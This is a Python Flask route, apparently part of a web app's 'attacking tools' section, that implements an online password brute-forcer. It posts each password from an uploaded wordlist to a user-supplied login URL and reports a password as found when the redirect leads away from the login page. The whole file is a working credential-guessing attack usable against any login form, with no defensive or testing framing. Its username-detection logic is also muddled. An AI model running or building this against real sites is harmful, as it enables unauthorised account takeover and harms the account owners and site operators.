from flask import Blueprint, request, render_template
import requests
from urllib.parse import urlparse

bruteforcer_tool_bp = Blueprint('bruteforcer_tool', __name__)

@bruteforcer_tool_bp.route('/bruteforcer_tool', methods=['GET', 'POST'])
def bruteforcer_tool():
    result = ""
    url = ""
    username = ""

    if request.method == 'POST':
        url = request.form.get('url')
        username = request.form.get('username')
        password_file = request.files.get('password_file')

        if not (url and username and password_file):
            result = "Please provide all inputs (URL, username, and password file)."
            return render_template('attacking tools/bruteforcer_tool.html', result=result, url=url, username=username)

        try:
            parsed_url = urlparse(url)
            login_path = parsed_url.path.rstrip('/')
            passwords = password_file.read().decode('utf-8').splitlines()

            valid_username = False  # Flag to track if any password didn't redirect back to login

            for password in passwords:
                with requests.Session() as session:
                    data = {
                        "username": username,
                        "password": password
                    }
                    response = session.post(url, data=data, allow_redirects=False)

                    if response.status_code == 302:
                        redirect_location = response.headers.get("Location", "")
                        redirect_path = urlparse(redirect_location).path.rstrip('/')

                        if redirect_path != login_path:
                            # Success
                            result = f"Success! Correct password is: {password}"
                            return render_template('attacking tools/bruteforcer_tool.html', result=result, url=url, username=username)
                        else:
                            valid_username = True  # Still redirecting to login, but username may exist
                    else:
                        # Not a redirect – assume login failure, but username may be valid
                        valid_username = True

            # If no password worked
            if valid_username:
                result = "No valid password found in the list."
            else:
                result = "Username not found."

        except Exception as e:
            result = f"Error: {str(e)}"

    return render_template('attacking tools/bruteforcer_tool.html', result=result, url=url, username=username)
